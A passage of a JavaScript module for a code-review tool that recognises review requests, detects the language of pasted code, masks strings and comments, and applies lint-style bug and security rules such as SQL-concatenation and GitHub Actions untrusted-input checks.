// void-review: skip-file (its rules contain the very patterns they look for)
// Verse reviews code. Shared by the page (instant checks) and /api/answer mode 'review' (the deeper read by the model).
// Someone pastes code and asks for a review: the quick checks below run in the browser at once (bugs, security holes, risky
// habits, with line numbers), then the model reads the whole thing. Keys and passwords in the paste are masked before
// anything is shown, logged or sent (redact, lib/automation-fix.js). The checks are tuned to say nothing rather than
// something wrong: each one looks for a pattern that is almost always a real problem.
import { redact, envName } from './automation-fix.js';
// a loop turn that first waits on a timer: await new Promise((s) => setTimeout(s, n)), await sleep(n), await delay(n), await wait(n)
const POLL_WAIT = /\bawait\s+(?:new\s+Promise\s*\([^\n]*\bsetTimeout\b|(?:sleep|delay|wait|pause)\s*\()/;

// "review my code", "code review", "check this script", "what's wrong with my function", "is this query safe", "find bugs in this"
const NOUN = '(?:code|script|function|snippet|program|pull\\s+request|pr|diff|class|method|query|sql|component|module|file|regex|github\\s+action|(?:ci|actions?|github)\\s+workflow|workflow\\s+(?:file|ya?ml))'; // "audit my github actions", "check this ci workflow"
const ASKS = [
  new RegExp('^(?:please\\s+|pls\\s+|hey\\s+(?:verse|void),?\\s+)?(?:(?:can|could|would|will)\\s+you\\s+)?(?:please\\s+)?(?:do\\s+a\\s+)?(?:code[- ]?review|review|critique|audit|lint|look\\s+over|go\\s+over|sanity[- ]check|check|proofread|improve|refactor|clean\\s+up|find\\s+(?:the\\s+)?bugs?\\s+in|spot\\s+(?:the\\s+)?bugs?\\s+in)\\s+(?:of\\s+)?(?:my|this|the|these|that|our|a|some|following)?\\s*(?:[\\w#+.-]+\\s+){0,2}?' + NOUN + 's?\\b', 'i'),
  /^(?:code[- ]?review|review\s+(?:please|pls|this|it))\b/i,
  /^(?:lint|critique|audit)\s+(?:this|it|that)\s*:\s*\S/i,
  /^(?:check|review|lint|audit)\s+(?:my|this|the)\s+(?:python|py|javascript|js|typescript|ts|sql|bash|shell|go|golang|rust|java|php|ruby|c\+\+|c#|swift|kotlin)\s*:\s*\S/i, // "check my python: <code>" // "lint this: var x = 1" (a colon and something after it, so "audit this" alone stays a word ask)
  new RegExp('\\b(?:what\'?s|what\\s+is|anything|something)\\s+wrong\\s+with\\s+(?:my|this|the)\\s+(?:[\\w#+.-]+\\s+)?' + NOUN + '\\b', 'i'),
  new RegExp('\\b(?:is|does)\\s+(?:my|this|the)\\s+(?:[\\w#+.-]+\\s+)?' + NOUN + '\\s+(?:ok|okay|good|fine|right|correct|safe|secure|look\\s+(?:ok|okay|good|right|fine))\\b', 'i'),
  /\b(?:any|find(?:\s+the)?|spot(?:\s+the)?)\s+bugs?\s+in\s+(?:my|this|the|these)\b/i,
  /\b(?:be\s+my|act\s+as\s+(?:a|my)|you\s+are\s+my)\s+code\s+reviewer\b/i,
];
// "check my zip code", "review the dress code": a code that isn't program code; an STL or 3MF print file isn't either
const NOT_CODE = /\b(?:zip|area|postal|post|promo|promotional|discount|dress|morse|country|qr|coupon|gift|access|bar|cheat|tax|airport|iata|swift|sort|colou?r|hex|status|referral|invite|invitation|verification|confirmation|security|activation|redeem|voucher|pin|source\s+of)\s+codes?\b|\bcode\s+of\s+conduct\b|\bda\s+vinci\s+code\b|\b(?:stl|3mf)\b/i; // "check my stl file" is a print file for /stl/, not program code

export function isReviewAsk(text) {
  const s = String(text || '').trim();
  let first = s.split('\n')[0].replace(/\s*⏎.*$/, '').slice(0, 300);
  // a long pasted paragraph is judged by its opening sentence, so "is my code ok?" deep in prose isn't a review ask
  if (first.length > 160) first = first.split(/(?<=[.!?])\s+/)[0];
  if (NOT_CODE.test(first)) return false;
  if (ASKS.some((re) => re.test(first))) return true;
  // "review this python:" with the paste on the next lines: the first line asks for a review, names a language and ends at the colon
  if (s.includes('\n') && /:\s*$/.test(first) && /\b(?:review|check|lint|audit|critique)\b/i.test(first)) {
    const lang = langNamed(first);
    const rest = s.slice(s.indexOf('\n') + 1);
    if (rest.trim() && looksLikeCode(rest, lang || undefined)) return true;
  }
  return false;
}

// the code itself: the lines after the ask, or what follows "review this code:" on one line
export function codeOf(text) {
  const s = String(text || '').replace(/\s*⏎\s*/g, '\n');
  const lines = s.split('\n');
  let code = '';
  if (lines.length > 1 && (isReviewAsk(lines[0]) || isReviewAsk(s))) code = lines.slice(1).join('\n');
  else if (lines.length > 1) code = s;
  else { const k = s.search(/[:?]/); code = k > 0 && k < 120 && isReviewAsk(s.slice(0, k) + ': x') ? s.slice(k + 1).trim() : (isReviewAsk(s) ? '' : s); } // "review this: <code>", "is this code safe? <code>"
  code = code.replace(/^\s*```[\w.+#-]*[ \t]*\n?/, '').replace(/\n?```\s*$/, '');
  return code.replace(/^\n+|\s+$/g, '');
}

// enough code-like text to review (not a sentence)
// lang: the language the ask names ("review this python: ..."), so one short line in that language is enough
export function looksLikeCode(code, lang) {
  const s = String(code || '');
  if (s.trim().length < 8) return false;
  if (!lang && langOf(s) === 'yaml') lang = 'yaml'; // a pasted workflow or manifest counts as YAML even when the ask doesn't say so
  let n = 0;
  if (/[{};]\s*$/m.test(s)) n++;
  if (/\b(?:function|const|let|var|def|class|import|from|return|if|else|elif|for|while|public|private|static|(?:verse|void)|func|fn|package|SELECT|INSERT|UPDATE|DELETE|CREATE|echo|fi|done|then|async|await|lambda|struct|impl|module|require|except|raise|try|catch|throw|assert|val|guard|DROP|ALTER|TRUNCATE|GRANT|REVOKE)\b/.test(s)) n++;
  if (/^\s*print\s+['"]/m.test(s)) n++; // Python 2's print 'x'
  if (/^\s*(?:FROM|RUN|COPY|ADD|ENV|ARG|EXPOSE|CMD|ENTRYPOINT|WORKDIR|USER|HEALTHCHECK)\s+\S/m.test(s)) n++; // a Dockerfile instruction (upper case, as written)
  if (lang === 'yaml' && /^\s*(?:-\s+)?[\w.-]+:(?:\s|$)/m.test(s)) n++; // key: value
  if (lang === 'powershell' && /\b[A-Z][a-z]+-[A-Z]\w+\b|\$\w+/.test(s)) n++; // Verb-Noun cmdlets, $variables
  if (lang === 'lua' && /\blocal\s+\w|\bfunction\b|^\s*end\s*$/m.test(s)) n++;
  if (/[=!<>]=|=>|->|\+\+|&&|\|\||::|:=|\w\(|\)\s*[{:]|\w\.\w+\s*[-+*/]?=[^=]/.test(s)) n++;
  if (/^(?: {2,}|\t)\S/m.test(s)) n++;
  if (/^\s*(?:#!|<\?php|<[a-z]+[\s>]|#include|@\w+)/m.test(s)) n++;
  if (/^\s*(?:const\s+|let\s+|var\s+)?[A-Za-z_$][\w$.]*\s*:?=\s*(?:["'`\[{]|-?\d|true\b|false\b|null\b|nil\b|None\b)[^\n]*$/.test(s.trim())) n += 2; // the whole paste is one assignment: password = "…" (or Go's password := "…")
  if (/^\s*[\w$.]+\([^()]*\)\s*;?\s*$/.test(s) && /[.(_$]|[a-z][A-Z]/.test(s.replace(/\(.*/, '(').slice(0, 60))) n++; // the whole paste is one call: eval(userInput)
  return n >= 2 || (n >= 1 && (!!lang || /^(?:shell|sql|python)$/.test(langOf(s)))) || /^\s*(?:sudo\s+)?(?:rm|cp|mv|chmod|chown|curl|wget|git|npm|pip|docker|kubectl|eval)\s+-?\S/m.test(s) || (lang === 'shell' && /^\s*(?:cat|grep|sed|awk|find|ls|echo|export|source)\s+\S/m.test(s));
}

// the language when the ask names it: "is this python code ok"
const NAMED = [['powershell', /\bpowershell\b|\bpwsh\b|\bps1\b/], ['terraform', /\bterraform\b|\bhcl\b|\btf\s*:/], ['dockerfile', /\bdocker\s*file\b|\bcontainerfile\b/], ['yaml', /\bya?ml\b|\bgithub\s+actions?\b|\b(?:ci|actions?|github)\s+workflows?\b|\bworkflow\s+file\b/], ['lua', /\blua\b/], ['perl', /\bperl\b/], ['python', /\bpython\b|\bpy\b/], ['typescript', /\btypescript\b|\bts\b/], ['javascript', /\bjavascript\b|\bjs\b|\bnode(?:\.?js)?\b|\breact\b/], ['sql', /\bsql\b|\bquery\b/], ['shell', /\bbash\b|\bshell\b|\bsh\b|\bzsh\b/], ['go', /\bgolang\b|\bgo\s+code\b|\bgo\s*:|\b(?:this|my|the|some)\s+go\s*$/], ['rust', /\brust\b/], ['java', /\bjava\b/], ['csharp', /\bc#|\bc\s*sharp\b/], ['php', /\bphp\b/], ['ruby', /\bruby\b/], ['kotlin', /\bkotlin\b/], ['swift', /\bswift\b/], ['c', /\bc\+\+|\bcpp\b|\bc\s+code\b|\bc\s*:|\b(?:this|my|the|some)\s+c\s*$/], ['html', /\bhtml\b|\bmarkup\b/], ['css', /\bcss\b|\bstylesheet\b|\bscss\b/]]; // markup last: "js that builds html" is JavaScript
export function langNamed(ask) { const a = String(ask || '').toLowerCase(); for (const [l, re] of NAMED) if (re.test(a)) return l; return null; }

export function langOf(code) {
  const s = String(code || '');
  // YAML first, before its run: blocks read as shell: a GitHub Actions workflow (jobs: with steps or runs-on) or a Kubernetes manifest
  if ((/^jobs:\s*$/m.test(s) && /^\s*(?:-\s+)?(?:runs-on|steps|uses):/m.test(s)) || (/^apiVersion:\s*\S/m.test(s) && /^kind:\s*\S/m.test(s))) return 'yaml';
  if (/^\s*#!.*\b(?:ba|z|k)?sh\b/m.test(s) || (/\b(?:fi|done|esac)\s*$/m.test(s) && /\b(?:then|do)\b/.test(s)) || /^\s*(?:sudo\s+)?(?:rm|cp|mv|echo|export|cd|apt(?:-get)?|chmod|curl|wget)\s/m.test(s) && !/[;{]\s*$/m.test(s)) return 'shell';
  if (/<\?php|\$\w+\s*->/.test(s)) return 'php';
  if (/^\s*(?:SELECT|INSERT\s+INTO|UPDATE\s+\w+\s+SET|DELETE\s+FROM|CREATE\s+(?:TABLE|INDEX|VIEW)|ALTER\s+TABLE|DROP\s+TABLE|WITH\s+\w+\s+AS)\b/im.test(s) && !/[{}]|\bdef\b|\bfunction\b|=>/.test(s)) return 'sql';
  if (/^\s*def\s+\w+\s*\([^)]*\)\s*(?:->\s*[\w\[\], ]+)?:/m.test(s) && !/[{};]\s*$/m.test(s)) return 'python';
  if (/^\s*(?:def|class)\s+\w+.*:\s*$|^\s*(?:import\s+\w+|from\s+[\w.]+\s+import)\b|^\s*(?:elif|except|try)\b.*:\s*$|\bprint\(|\bself\.|\bNone\b|\bTrue\b|\bFalse\b/m.test(s) && !/[{};]\s*$/m.test(s)) return 'python';
  if (/^\s*package\s+\w+|\bfunc\s+\w*\s*\(|:=/m.test(s) && !/\bfunction\b|=>/.test(s)) return 'go';
  if (/\bfn\s+\w+\s*\(|\blet\s+mut\b|\bimpl\b|println!/.test(s)) return 'rust';
  if (/\bpublic\s+(?:static\s+)?(?:class|(?:verse|void)|int|string|String)\b|System\.out\.|Console\.Write/.test(s)) return /Console\.|\bstring\b|\busing\s+System/.test(s) ? 'csharp' : 'java';
  if (/^\s*#include\b|\bstd::|\bprintf\s*\(|\bint\s+main\s*\(/m.test(s)) return 'c';
  if (/^\s*(?:def\s+\w+|end|puts\s)/m.test(s) && /^\s*end\s*$/m.test(s)) return 'ruby';
  if (/^\s*<(?:!doctype|html|div|body|head|p|span|a|ul|li|form|input|button|section|main)\b/im.test(s) && !/\bfunction\b|=>/.test(s.replace(/<script[\s\S]*?<\/script>/gi, ''))) return 'html';
  if (/^\s*[.#]?[\w-]+(?:\s*[,>+~]\s*[.#]?[\w-]+)*\s*\{[^}]*:[^}]*\}/m.test(s) && !/\bfunction\b|=>|\bconst\b/.test(s)) return 'css';
  if (/\b(?:interface|type)\s+\w+\s*[={]|:\s*(?:string|number|boolean|any)\b|\bas\s+const\b/.test(s)) return 'typescript';
  if (/\b(?:function|const|let|var|=>|console\.|document\.|require\(|import\s.+\sfrom\s|export\s+(?:default|const|function))\b|=>/.test(s)) return 'javascript';
  return 'code';
}
const C_LIKE = new Set(['javascript', 'typescript', 'java', 'csharp', 'c', 'go', 'rust', 'php', 'kotlin', 'swift', 'css', 'code']);

// strings and comments become spaces (quotes kept, line breaks kept), so a rule never fires on text inside a string or a comment
export function mask(code, lang) {
  const s = String(code || ''), py = lang === 'python', sh = /^(?:shell|ruby|dockerfile|yaml|perl|powershell|terraform)$/.test(lang), sql = lang === 'sql' || lang === 'lua';
  let out = '', i = 0;
  const blank = (t) => t.replace(/[^\n]/g, ' ');
  while (i < s.length) {
    const c = s[i], two = s.slice(i, i + 2);
    if ((C_LIKE.has(lang) && two === '//') || (sql && two === '--') || ((py || sh) && c === '#' && !(sh && s[i - 1] === '$')) || (lang === 'php' && c === '#')) {
      const j = s.indexOf('\n', i); const end = j < 0 ? s.length : j; out += blank(s.slice(i, end)); i = end; continue;
    }
    if ((C_LIKE.has(lang) || sql) && two === '/*') { const j = s.indexOf('*/', i + 2); const end = j < 0 ? s.length : j + 2; out += blank(s.slice(i, end)); i = end; continue; }
    if (py && (s.startsWith('"""', i) || s.startsWith("'''", i))) { const q = s.slice(i, i + 3), j = s.indexOf(q, i + 3), end = j < 0 ? s.length : j + 3; out += q + blank(s.slice(i + 3, Math.max(i + 3, end - 3))) + (j < 0 ? '' : q); i = end; continue; }
    if (c === '"' || c === "'" || (c === '`' && !py && !sql)) {
      let j = i + 1;
      while (j < s.length && s[j] !== c && !(s[j] === '\n' && c !== '`')) { if (s[j] === '\\') j++; j++; }
      out += c + blank(s.slice(i + 1, j)) + (s[j] === c ? c : ''); i = s[j] === c ? j + 1 : j; continue;
    }
    out += c; i++;
  }
  return out;
}

// One rule = [id, kind, languages ('*' = any), test(maskedLine, rawLine, ctx) -> bool, plain message, fix (optional)]
// kind: 'bug' (wrong result or crash), 'risk' (security or data loss), 'style' (works, but easy to get wrong later)
const JS = ['javascript', 'typescript'];
// event fields anyone outside the repo can set (GitHub's list of untrusted input), as they appear inside ${{ }}
const GHA_UNTRUSTED = /\$\{\{[^}]*\b(?:github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.(?:ref|label)|head\.repo\.default_branch)|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|head_commit\.(?:message|author\.(?:email|name))|commits\b[^}]*\.(?:message|author\.(?:email|name))|workflow_run\.(?:head_branch|head_commit\.message)|pages\b[^}]*\.page_name)|github\.head_ref)\b/;
// innerHTML built only from fixed text: string literals, numbers, ALL_CAPS constants (HEX[c], COLORS), and the item of a
// .map over a literal array or a constant ([1, 2, 3].map((n) => '<b>' + n + '</b>')). Nothing in it can come from a user,
// so it can't carry HTML anyone else wrote. Any other name (text, data.name, e.target.value, a call) keeps the finding.
const SAFE_METHODS = /^(?:map|join|filter|slice|concat|flat|flatMap|reverse|toFixed|toString|toUpperCase|toLowerCase|trim|padStart|padEnd|repeat|length)$/;
function constantHtml(st, rawSt) {
  const at = st.search(/\.(?:innerHTML|outerHTML)\s*\+?=/); if (at < 0) return false;
  const from = st.indexOf('=', at) + 1;
  let end = st.length, d = 0;
  for (let k = from; k < st.length; k++) { const c = st[k]; if ('([{'.includes(c)) d++; else if (')]}'.includes(c)) { if (!d) { end = k; break; } d--; } else if (c === ';' && !d) { end = k; break; } }
  let rhs = st.slice(from, end);
  // a template literal's ${…} is blanked by the mask: put its expressions back as code
  const raw = (rawSt || '').slice(from, end);
  for (const t of raw.matchAll(/\$\{([^}]*)\}/g)) rhs += ' + (' + t[1] + ')';
  rhs = rhs.replace(/(['"`])\s*\1/g, ' ').replace(/\b\d[\d_]*(?:\.\d+)?(?:e[+-]?\d+)?\b/gi, ' ');
  const safe = new Set(['true', 'false', 'null', 'undefined']);
  for (const p of rhs.matchAll(/(?:\[[^\][a-zA-Z_$]*\]|\b[A-Z][A-Z0-9_]*\b(?:\s*\.\s*[A-Za-z_$][\w$]*)*)\s*\.\s*(?:map|flatMap|filter|forEach)\s*\(\s*(?:\(([^)]*)\)|([A-Za-z_$][\w$]*))\s*=>/g))
    for (const n of (p[1] || p[2] || '').split(',')) if (n.trim()) safe.add(n.trim());
  for (const t of rhs.matchAll(/(\.\s*)?([A-Za-z_$][\w$]*)((?:\s*\.\s*[A-Za-z_$][\w$]*)*)/g)) {
    const [, dot, root, rest] = t, props = rest.split('.').map((w) => w.trim()).filter(Boolean);
    if (dot) { if (!SAFE_METHODS.test(root) || !props.every((w) => SAFE_METHODS.test(w))) return false; continue; }
    if (/^[A-Z][A-Z0-9_]*$/.test(root)) continue; // a constant, and anything read off it
    if (safe.has(root)) continue; // an item of a fixed list, and what is read off it
    return false;
  }
  return true;
}

// The markup came from a builder in this same file whose body escapes (lis = rows.map((p) => rowHtml(p, esc)) and the
// like): the esc call sits inside the builder, so the assignment line alone looks unescaped. Exempt when the right-hand
// side calls a function defined in this file whose nearby body uses esc()/escape, or carries a plain name declared above
// from esc or from such a builder. A builder whose body does not escape keeps the finding.
// an escaping helper by its usual names: esc, escape, and either with a capitalised suffix (escHtml, escXml, escAttr, escapeHtml);
// a lower-case run after it (escalate, escaped) is a different word
const ESC_NAME = String.raw`esc(?:ape)?(?:[A-Z][\w$]*)?`;
const ESC_CALL = new RegExp(String.raw`\b${ESC_NAME}\s*\(|[(,]\s*(?:[\w$]+\.)?${ESC_NAME}\s*[,)]`);
// the whole markup build an innerHTML line starts, read on until its brackets close and it ends with ';' (a .map((n) => { ... })
// callback has semicolons of its own, so the plain statement stops too early); at most 30 lines
function wholeBuild(r, x) {
  const depth = (t) => (t.match(/[([{]/g) || []).length - (t.match(/[)\]}]/g) || []).length;
  let st = r, d = depth(r), last = r;
  for (let k = 1; k <= 30 && !(d <= 0 && /;\s*(?:\/\/.*)?$/.test(last)); k++) { const n = x.nextRaw(k); if (!n) break; st += ' ' + n; d += depth(n); last = n; }
  return st;
}
function builderEscapes(st, all, prev) {
  const defEscapes = (name) => { if (SAFE_METHODS.test(name)) return false;
    const d = all.search(new RegExp('(?:^|\\n)[^\\n]*(?:function\\s+' + name + '\\s*\\(|(?:const|let|var)\\s+' + name + '\\s*=\\s*(?:async\\s*)?(?:function\\b|\\())'));
    return d >= 0 && ESC_CALL.test(all.slice(d, d + 1600)); };
  const calls = (s) => [...s.matchAll(/([A-Za-z_$][\w$]*)\s*\(/g)].map((t) => t[1]);
  const from = st.search(/\.(?:innerHTML|outerHTML)\s*\+?=/); const rhs = from < 0 ? st : st.slice(st.indexOf('=', from) + 1);
  if (calls(rhs).some(defEscapes)) return true;
  for (const t of rhs.matchAll(/[+(,]\s*([A-Za-z_$][\w$]*)\s*(?=[+;,)\s]|$)/g)) {
    const d = (prev.match(new RegExp('(?:const|let|var)\\s+' + t[1] + '\\s*=[^\\n]*', 'g')) || []).pop();
    if (d && (ESC_CALL.test(d) || calls(d).some(defEscapes))) return true;
  }
  return false;
}
// A template SQL literal whose only ${…} are bare names standing where a whole clause goes (right after WHERE, AND, OR or HAVING), with the
// values bound separately (a ? placeholder in the text and .bind(...) after it): `… WHERE ${where} ORDER BY … LIMIT ?`.bind(...args, n). The
// names are fragments the code assembled from fixed text; a value pasted into a comparison (WHERE id = ${id}), inside quotes, or in place of a
// table or column name is still flagged.
function clauseFragmentsBound(body, after) {
  if (!/\?/.test(body) || !/^\s*\.\s*bind\s*\(/.test(after.replace(/^\s*\)/, ''))) return false;
  const holes = [...body.matchAll(/\$\{([^}]*)\}/g)];
  return holes.every((h) => /^\s*[A-Za-z_$][\w$]*\s*$/.test(h[1]) && /\b(?:WHERE|AND|OR|HAVING)\s+$/i.test(body.slice(0, h.index)));
}
// A value pasted into the SQL text, judged next to the SQL literal itself: the literal is followed or preceded by a
// concatenation, formatted with % or .format(), or interpolated inside (template `${}`, f-string {}, PHP "$x", Ruby #{}).
// A concatenation elsewhere on the line (a bound value, a log message after .bind(...)) is not the query.
function sqlPasted(r, lang) {
  const re = /(['"`])((?:\\.|(?!\1)[^\\])*?)\1/g; let m;
  while ((m = re.exec(r))) {
    const q = m[1], body = m[2], before = r.slice(0, m.index), after = r.slice(m.index + m[0].length);
    if (!/(?:^|[\s(])(?:SELECT|INSERT\s+INTO|UPDATE\s+\w+\s+SET|DELETE\s+FROM)\b/i.test(body)) continue;
    if (/^\s*(?:\+\s*[\w$(]|\.\s*\$|\.\s*format\s*\(|%\s*[\w(])/.test(after)) return true;
    if (/[\w$)\]]\s*\+\s*$/.test(before) || /\$[\w\]'"[]*\s*\.\s*$/.test(before)) return true;
    if (q === '`' && /\$\{/.test(body) && !clauseFragmentsBound(body, after)) return true;
    if (/\bf$/.test(before) && /\{/.test(body)) return true;
    if (lang === 'php' && q === '"' && /\$[A-Za-z_]/.test(body)) return true;
    if (lang === 'ruby' && q === '"' && /#\{/.test(body)) return true;
  }
  return false;
}
// Git's conflict markers left in a file: a merge committed half-done (#291 put them in the growth ledger, which then could
// not be read on the live site). The start and end lines always count; a bare ======= only in a file that also has a start
// line, since Markdown underlines a heading with = signs. Every changed file is checked, of any type (tools/review-pr.mjs),
// and the whole tree before a push (tools/checks.mjs) and after merging main (tools/merge-main.mjs).
const MARK_EDGE = /^(?:<{7}|>{7})(?: |$)/, MARK_MID = /^={7}$/;
export function conflictMarkers(text) {
  const lines = String(text || '').split('\n'), out = [], started = lines.some((l) => /^<{7}(?: |$)/.test(l));
  lines.forEach((l, i) => { if (MARK_EDGE.test(l) || (started && MARK_MID.test(l))) out.push({ line: i + 1, text: l.slice(0, 80) }); });
  return out;
}
export const CONFLICT_MESSAGE = 'a git conflict marker: this file was committed in the middle of a merge, so it is broken (JSON will not parse, code will not run). Settle the conflict (node tools/merge-main.mjs keeps both sides of the append-only records) and remove every marker line.';

// For undefined-constant: the UPPER_CASE names a module declares anywhere (const/let/var/function/class, destructuring, import
// lists, parameters, catch), worked out once per file. Built-in globals spelled in capitals are never flagged.
const CAPS_GLOBALS = new Set(['JSON', 'URL', 'CSS', 'NaN', 'BYTES_PER_ELEMENT']);
let capsFile = { raw: null, module: false, declared: new Set(), lines: [] };
// JavaScript as code only: comments, strings, template text and regex literals blanked (lengths and lines kept). The shared mask
// loses its place after a regex holding a quote, so this rule scans the raw file itself.
export function jsCodeOnly(t) {
  let out = '', i = 0, last = '';
  const blank = (j) => { out += t.slice(i, j).replace(/[^\n]/g, ' '); i = j; };
  while (i < t.length) {
    const c = t[i], d = t[i + 1];
    if (c === '/' && d === '/') { let j = t.indexOf('\n', i); blank(j < 0 ? t.length : j); continue; }
    if (c === '/' && d === '*') { const j = t.indexOf('*/', i + 2); blank(j < 0 ? t.length : j + 2); continue; }
    if (c === '"' || c === "'" || c === '`') {
      let j = i + 1; while (j < t.length && t[j] !== c && (c === '`' || t[j] !== '\n')) j += t[j] === '\\' ? 2 : 1;
      blank(Math.min(j + 1, t.length)); last = c; continue;
    }
    if (c === '/' && (/[(,=:[!&|?{};>+\-*%~^]/.test(last) || last === '' || /\b(?:return|typeof|case|in|of|delete|(?:verse|void)|throw)\s*$/.test(out.slice(-14)))) {
      let j = i + 1, cls = false;
      while (j < t.length && t[j] !== '\n' && (cls || t[j] !== '/')) { if (t[j] === '\\') j++; else if (t[j] === '[') cls = true; else if (t[j] === ']') cls = false; j++; }
      if (t[j] === '/') { j++; while (/[a-z]/.test(t[j] || '')) j++; blank(j); last = '/'; continue; }
    }
    out += c; if (!/\s/.test(c)) last = c; i++;
  }
  return out;
}
function capsOf(ctx) {
  const raw = ctx.all();
  if (capsFile.raw === raw) return capsFile;
  const t = jsCodeOnly(raw), declared = new Set();
  const names = (s) => { for (const n of String(s || '').matchAll(/\b[A-Z][A-Z0-9_]{2,}\b/g)) declared.add(n[0]); };
  for (const m of t.matchAll(/\b(?:const|let|var|function\*?|class)\s+([A-Za-z_$][\w$]*)/g)) declared.add(m[1]);
  for (const m of t.matchAll(/\b(?:const|let|var)\s[^;]*/g)) { // const A = 1, B = 2, { C } = x
    for (const d of m[0].matchAll(/,\s*([A-Za-z_$][\w$]*)\s*=(?![=>])/g)) declared.add(d[1]);
    for (const d of m[0].matchAll(/,\s*([{[][^=]*[}\]])\s*=(?![=>])/g)) names(d[1]);
  }
  for (const m of t.matchAll(/\b(?:const|let|var)\s*([{[][^;\n]*[}\]])\s*=/g)) names(m[1]);
  for (const m of t.matchAll(/\bimport\b([^;]*?)\bfrom\b/g)) names(m[1]);
  for (const m of t.matchAll(/\bfunction\b[^(]*\(([^)]*)\)/g)) names(m[1]);
  for (const m of t.matchAll(/\(([^()]*)\)\s*=>/g)) names(m[1]);
  for (const m of t.matchAll(/\bcatch\s*\(([^)]*)\)/g)) names(m[1]);
  capsFile = { raw, module: /^\s*(?:import|export)\b/m.test(t), declared, lines: t.split('\n') };
  return capsFile;
}
/** the UPPER_CASE names a line uses that its module never declares or imports (the line found through ctx.prev) */
export function undefinedConstants(m0, ctx) {
  if (!/\b[A-Z][A-Z0-9_]{2,}\b/.test(m0)) return [];
  const f = capsOf(ctx);
  if (!f.module) return [];
  const before = ctx.prev();
  // an import or re-export statement only names things; the rest of the line is checked (a pasted one-line snippet)
  const m = (f.lines[before ? before.split('\n').length : 0] || '').replace(/\b(?:import\b[^;]*?\bfrom|export\s*(?:\{[^}]*\}|\*(?:\s+as\s+\w+)?)\s*from)\s*;?/g, ' ');
  return [...m.matchAll(/(?<![\w$.])([A-Z][A-Z0-9_]{2,})(?![\w$])(?!\s*:(?!:))/g)].map((x) => x[1])
    .filter((n) => !f.declared.has(n) && !CAPS_GLOBALS.has(n) && !new RegExp('\\btypeof\\s+' + n + '\\b').test(m));
}

// float-equality: a value a function rounds to k places (return Math.round(v * 100) / 100) is the same double as a literal
// with k places or fewer, so f(x) === 0.15 is exact by construction. True when every comparison on the line with a decimal
// binary cannot hold is against a call to such a function in this file (every return in it rounded, or a whole number).
function roundedPlaces(name, all) {
  const at = new RegExp('function\\s+' + name.replace(/\$/g, '\\$') + '\\s*\\([^)]*\\)\\s*\\{').exec(all);
  if (!at) return -1;
  let d = 0, e = all.length; for (let k = at.index + at[0].length - 1; k < all.length; k++) { if (all[k] === '{') d++; else if (all[k] === '}' && !--d) { e = k; break; } }
  const rets = all.slice(at.index + at[0].length, e).match(/\breturn\b[^;\n}]*/g) || [];
  let places = Infinity;
  for (const ret of rets) {
    if (/^return\s+-?\d+\s*$/.test(ret)) continue; // a whole number
    const k = /^return\s+Math\.round\s*\(.*\)\s*\/\s*(10+)\s*$/.exec(ret.trim());
    if (!k) return -1;
    places = Math.min(places, k[1].length - 1);
  }
  return places === Infinity ? -1 : places;
}
function roundedOnly(line, all) {
  const odd = (d) => ![1, 2, 4, 8, 16, 32].some((k) => Number.isInteger(Number(d) * k));
  const name = (s) => { const n = /([\w$]+)\s*$/.exec(s); return n ? n[1] : ''; };
  const callBefore = (i) => { let k = i - 1; while (k >= 0 && /\s/.test(line[k])) k--; if (line[k] !== ')') return ''; let d = 0; for (; k >= 0; k--) { if (line[k] === ')') d++; else if (line[k] === '(' && !--d) break; } return name(line.slice(0, k)); };
  const callAfter = (i) => { const n = /^\s*([\w$]+)\s*\(/.exec(line.slice(i)); return n ? n[1] : ''; };
  const re = /[=!]==?\s*(-?\d*\.\d+)|(\d*\.\d+)\s*[=!]==?/g;
  let hit, any = false;
  while ((hit = re.exec(line))) {
    const lit = hit[1] || hit[2];
    if (!odd(lit)) continue;
    const fn = hit[1] ? callBefore(hit.index) : callAfter(hit.index + hit[0].length);
    const places = fn ? roundedPlaces(fn, all) : -1;
    if (places < 0 || (lit.split('.')[1] || '').length > places) return false;
    any = true;
  }
  return any;
}

const RULES = [
  // ESLint's no-undef, for the names that matter most: an UPPER_CASE constant an ES module uses but never declares or imports is a
  // ReferenceError the first time that line runs (#250 used RUN_CAP_DAY and QUEUE_DEDUPE_MS with no definition anywhere; every
  // hook run threw until b2e2a2d). Modules only: a classic script may read a constant another script defined.
  ['undefined-constant', 'bug', JS, (m, r, ctx) => undefinedConstants(m, ctx).length > 0,
    'this UPPER_CASE name is never declared or imported in this file, so the line throws ReferenceError when it runs. Define it, or import it from the module that exports it.'],
  ['assign-in-condition', 'bug', [...JS, 'java', 'csharp', 'c', 'php', 'python'], (m) => /\b(?:if|while)\s*\(\s*!?\s*[A-Za-z_$][\w$.[\]]*\s*=\s*[^=>]/.test(m) || /^\s*if\s+[A-Za-z_$]\w*\s*=\s/.test(m),
    'an assignment (=) inside the condition: it sets the value and is then always true or false. To compare, use === (or == outside JavaScript).'],
  ['loose-equality', 'style', JS, (m) => /[^=!<>]==[^=]|!=[^=]/.test(m) && !/[=!]=\s*null\b|\bnull\s*[=!]=[^=]/.test(m),
    '== and != convert types before comparing ("0" == 0 and "" == false are both true). === and !== compare exactly.'],
  ['nan-compare', 'bug', [...JS, 'java', 'csharp', 'python'], (m) => /[=!]==?\s*(?:NaN|float\(\s*'nan'\s*\))|\bNaN\s*[=!]==?/.test(m),
    'nothing is equal to NaN, not even NaN, so this comparison is always false. Use Number.isNaN(x) (math.isnan(x) in Python).'],
  ['typeof-typo', 'bug', JS, (m, r) => { const t = r.match(/typeof\s+[\w$.]+\s*[=!]==?\s*(['"])(\w*)\1/); return !!t && !/^(?:undefined|object|boolean|number|bigint|string|symbol|function)$/.test(t[2]); },
    'typeof never returns that word, so this check never passes. It returns one of: "undefined", "object", "boolean", "number", "bigint", "string", "symbol", "function".'],
  ['foreach-async', 'bug', JS, (m) => /\.forEach\(\s*async\b/.test(m),
    'forEach does not wait for async callbacks: the code after it runs before they finish, and their errors are lost. Use for (const x of items) { await … } or await Promise.all(items.map(async …)).'],
  // for…in over an object is right: skip it when the line shows object iteration (a hasOwnProperty guard, or the key
  // used as a name: setAttribute(k, …), setProperty(k, …))
  ['for-in-array', 'risk', JS, (m) => { const f = m.match(/\bfor\s*\(\s*(?:const|let|var)\s+(\w+)\s+in\s+\w+/); if (!f) return false; const k = f[1];
